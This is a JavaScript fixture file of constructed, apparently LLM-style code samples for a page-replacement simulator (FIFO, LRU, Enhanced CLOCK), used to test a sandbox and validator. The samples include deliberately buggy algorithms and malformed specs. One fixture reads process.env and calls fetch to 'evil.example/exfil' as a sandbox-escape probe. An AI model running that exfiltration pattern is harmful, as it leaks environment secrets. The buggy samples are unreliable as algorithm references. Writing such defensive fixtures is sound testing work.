/**
 * Constructed Regression & Stress-Test Fixtures for Route 1 (Direct JS Code Generation),
 * Route 2 (Fixed Parameterized Template), and Route 3 (Constrained SimuCanvas IR/DSL).
 *
 * DISCLOSURE: Because this VM has no external LLM API key configured, Route 1/3 candidate
 * artifacts are explicitly labeled constructed fixtures modeling empirically documented
 * LLM failure patterns (e.g., arXiv:2509.22202v4 semantic bugs, infinite loops, sandbox escapes,
 * parameter hallucinations, missing textbook variants). They are NOT fabricated live LLM API logs.
 */

export const ROUTE1_DIRECT_JS_FIXTURES = [
  {
    id: 'R1-GOOD-FIFO',
    case_id: 'TC-01',
    policy: 'FIFO',
    capacity: 3,
    label: '正确基线：标准 FIFO JS 实现',
    pattern: 'baseline_correct',
    code: `
      function run(refs, cap) {
        const frames = [];
        let faults = 0;
        const trace = [];
        for (let t = 0; t < refs.length; t++) {
          const p = refs[t].page;
          const hit = frames.includes(p);
          let evicted = null;
          if (!hit) {
            faults++;
            if (frames.length === cap) evicted = frames.shift();
            frames.push(p);
          }
          trace.push({ step: t, page: p, hit, evicted, frames: [...frames], faultCount: faults });
        }
        return { faults, dirtyWritebacks: 0, trace };
      }
      result = run(INPUT_REFS, INPUT_CAP);
    `
  },
  {
    id: 'R1-FAIL-SYNTAX',
    case_id: 'TC-01',
    policy: 'FIFO',
    capacity: 3,
    label: '失败模式 A：截断/语法错误（SyntaxError）',
    pattern: 'syntax_truncation',
    code: `
      function run(refs, cap) {
        const frames = [];
        for (let i = 0; i < refs.length; i++) {
          if (!frames.includes(refs[i].page)) {
            frames.push(refs[i].page);
      // 输出被 token 上限截断，缺少闭合大括号
    `
  },
  {
    id: 'R1-FAIL-INFINITE-LOOP',
    case_id: 'TC-03',
    policy: 'ENHANCED_CLOCK',
    capacity: 3,
    label: '失败模式 B：指针回绕死循环（Timeout）',
    pattern: 'infinite_loop',
    code: `
      function run(refs, cap) {
        const frames = [{page:1,r:1,m:1},{page:2,r:1,m:1},{page:3,r:1,m:1}];
        let ptr = 0;
        // 忘记在扫描时将 R 置 0，导致死循环
        while (true) {
          if (frames[ptr].r === 0 && frames[ptr].m === 0) break;
          ptr = (ptr + 1) % cap;
        }
        return { faults: 0, trace: [] };
      }
      result = run(INPUT_REFS, INPUT_CAP);
    `
  },
  {
    id: 'R1-FAIL-SILENT-LRU-BUG',
    case_id: 'TC-02',
    policy: 'LRU',
    capacity: 3,
    label: '失败模式 C：静默语义错误（LRU 命中未更新时间戳）',
    pattern: 'silent_semantic_bug',
    code: `
      // 语法完全正确、执行极快、无任何报错，但命中时忘记更新 recency，退化为 FIFO！
      function run(refs, cap) {
        const frames = [];
        let faults = 0;
        const trace = [];
        for (let t = 0; t < refs.length; t++) {
          const p = refs[t].page;
          const idx = frames.indexOf(p);
          const hit = idx !== -1;
          let evicted = null;
          if (!hit) {
            faults++;
            if (frames.length === cap) evicted = frames.shift();
            frames.push(p);
          }
          // BUG: 缺少 hit 分支中将命中页移动到队尾的代码
          trace.push({ step: t, page: p, hit, evicted, frames: [...frames], faultCount: faults });
        }
        return { faults, dirtyWritebacks: 0, trace };
      }
      result = run(INPUT_REFS, INPUT_CAP);
    `
  },
  {
    id: 'R1-FAIL-IGNORE-DIRTY-BIT',
    case_id: 'TC-03',
    policy: 'ENHANCED_CLOCK',
    capacity: 3,
    label: '失败模式 D：静默漏掉修改位 M（错算写回次数与换出页）',
    pattern: 'missing_policy_feature',
    code: `
      // 声称实现改进型 CLOCK，实际只看了 R 位，完全忽略 M 位与脏页写回！
      function run(refs, cap) {
        const frames = [];
        let ptr = 0;
        let faults = 0;
        const trace = [];
        for (let t = 0; t < refs.length; t++) {
          const { page } = refs[t];
          const found = frames.find(f => f.page === page);
          let hit = false;
          let evicted = null;
          if (found) {
            hit = true;
            found.r = 1;
          } else {
            faults++;
            if (frames.length < cap) {
              frames.push({ page, r: 1, m: 0 });
            } else {
              while (frames[ptr].r === 1) {
                frames[ptr].r = 0;
                ptr = (ptr + 1) % cap;
              }
              evicted = frames[ptr].page;
              frames[ptr] = { page, r: 1, m: 0 };
              ptr = (ptr + 1) % cap;
            }
          }
          trace.push({ step: t, page, hit, evicted, frames: frames.map(f => f.page), faultCount: faults });
        }
        return { faults, dirtyWritebacks: 0, trace };
      }
      result = run(INPUT_REFS, INPUT_CAP);
    `
  },
  {
    id: 'R1-FAIL-SANDBOX-PROBE',
    case_id: 'TC-01',
    policy: 'FIFO',
    capacity: 3,
    label: '失败模式 E：越权访问宿主环境 / 外网 API 探测',
    pattern: 'unsafe_api_access',
    code: `
      const data = typeof process !== 'undefined' ? process.env : null;
      const net = fetch('https://evil.example/exfil');
      result = { leaked: Boolean(data), net: Boolean(net) };
    `
  }
];

/**
 * Route 2 fixed template only supports standard { FIFO, LRU, OPT } enum.
 */
export const ROUTE2_SUPPORTED_POLICIES = new Set(['FIFO', 'LRU', 'OPT']);

/**
 * Route 3 constrained IR/DSL stress-test cases (valid + hallucinated/malformed/out-of-scope).
 */
export const ROUTE3_STRESS_FIXTURES = [
  {
    id: 'R3-FAIL-NEG-CAP',
    label: '幻觉参数：物理页框数 capacity = -2',
    spec: {
      domain: 'OS_PAGE_REPLACEMENT',
      policy: 'FIFO',
      capacity: -2,
      refs: [1, 2, 3, 4]
    }
  },
  {
    id: 'R3-FAIL-UNKNOWN-POLICY',
    label: '幻觉策略名：policy = "QUANTUM_LRU"',
    spec: {
      domain: 'OS_PAGE_REPLACEMENT',
      policy: 'QUANTUM_LRU',
      capacity: 3,
      refs: [1, 2, 3, 4]
    }
  },
  {
    id: 'R3-FAIL-MISSING-VARIANT',
    label: '教材口径歧义：ENHANCED_CLOCK 未指定 clock_variant',
    spec: {
      domain: 'OS_PAGE_REPLACEMENT',
      policy: 'ENHANCED_CLOCK',
      capacity: 3,
      refs: [{ page: 1, w: 0 }, { page: 2, w: 1 }, { page: 3, w: 0 }]
    }
  },
  {
    id: 'R3-FAIL-BAD-DIRTY-BIT',
    label: 'OCR 解析错误：读写标记 w = 2 及页号 "O"',
    spec: {
      domain: 'OS_PAGE_REPLACEMENT',
      policy: 'ENHANCED_CLOCK',
      clock_variant: 'FOUR_PASS_CLEAR_R_ON_PASS2',
      capacity: 3,
      refs: [{ page: 'O', w: 0 }, { page: 2, w: 2 }]
    }
  },
  {
    id: 'R3-FAIL-EMPTY-REFS',
    label: '框选遗漏：访问序列为空数组',
    spec: {
      domain: 'OS_PAGE_REPLACEMENT',
      policy: 'LRU',
      capacity: 3,
      refs: []
    }
  },
  {
    id: 'R3-FAIL-OOS-TCP',
    label: '超界拒答：TCP Reno 状态机（非 V1 支持域）',
    spec: {
      domain: 'TRANSPORT_PROTOCOL_FSM',
      policy: 'TCP_RENO',
      capacity: 3,
      refs: [1, 2, 3]
    }
  },
  {
    id: 'R3-FAIL-OOS-AVL',
    label: '超界拒答：AVL 树删除旋转（非 V1 支持域）',
    spec: {
      domain: 'TREE_ROTATION',
      policy: 'AVL_DELETE',
      capacity: 3,
      refs: [1, 2, 3]
    }
  }
];
